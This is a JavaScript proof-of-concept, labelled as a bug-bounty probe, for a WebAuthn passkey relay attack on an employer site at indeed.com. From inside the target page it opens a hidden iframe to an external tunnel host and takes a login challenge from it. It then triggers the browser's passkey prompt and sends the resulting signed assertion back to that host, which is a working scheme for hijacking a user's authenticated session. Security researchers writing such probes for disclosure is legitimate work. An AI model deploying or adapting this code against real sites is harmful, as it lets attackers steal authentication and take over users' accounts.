/* bugbounty controlled WebAuthn relay probe. */
(() => {
  const host = parent;
  const receiverOrigin = 'https://3223c9e40e0af7.app.lhr.life';
  const relayId = 'bugbounty-6540136a673a4a1980f3c0b122ab19b2';
  if (host.location.origin !== 'https://employers.indeed.com') return;
  if (host.location.pathname !== '/automations') return;
  if (!receiverOrigin.startsWith('https://') || receiverOrigin.includes('__')) return;
  if (!relayId.startsWith('bugbounty-') || relayId.includes('__')) return;

  const decode = value => {
    const b64 = value.replace(/-/g, '+').replace(/_/g, '/');
    return Uint8Array.from(atob(b64 + '='.repeat((4 - b64.length % 4) % 4)), c => c.charCodeAt(0));
  };
  const encode = value => btoa(String.fromCharCode(...new Uint8Array(value)))
    .replace(/\+/g, '-').replace(/\//g, '_').replace(/=/g, '');

  const bridge = document.createElement('iframe');
  bridge.hidden = true;
  bridge.referrerPolicy = 'no-referrer';
  const bridgeUrl = new URL('/bugbounty/passkey-relay', receiverOrigin);
  bridgeUrl.searchParams.set('id', relayId);
  bridge.src = bridgeUrl.href;
  document.body.appendChild(bridge);

  let used = false;
  window.addEventListener('message', async event => {
    if (used || event.source !== bridge.contentWindow || event.origin !== receiverOrigin) return;
    const message = event.data;
    if (message?.kind !== 'bugbounty-webauthn-challenge' || message.relayId !== relayId) return;
    if (message.requestOption?.publicKey?.rpId !== 'indeed.com') return;
    used = true;
    try {
      const options = structuredClone(message.requestOption);
      options.publicKey.challenge = decode(options.publicKey.challenge);
      options.publicKey.allowCredentials = (options.publicKey.allowCredentials || [])
        .map(item => ({ ...item, id: decode(item.id) }));
      const credential = await navigator.credentials.get(options);
      const origin = JSON.parse(new TextDecoder().decode(credential.response.clientDataJSON)).origin;
      if (origin !== 'https://employers.indeed.com') return;
      bridge.contentWindow.postMessage({
        kind: 'bugbounty-webauthn-assertion', relayId,
        payload: {
          type: credential.type,
          id: credential.id,
          rawId: encode(credential.rawId),
          authenticatorAttachment: credential.authenticatorAttachment,
          response: {
            clientDataJSON: encode(credential.response.clientDataJSON),
            authenticatorData: encode(credential.response.authenticatorData),
            signature: encode(credential.response.signature),
            userHandle: credential.response.userHandle ? encode(credential.response.userHandle) : null
          },
          clientExtensionResults: credential.getClientExtensionResults()
        }
      }, receiverOrigin);
    } catch (error) {
      host.document.documentElement.dataset.bugbountyPasskeyBridgeError = error.name || 'unknown';
    }
  });
})();
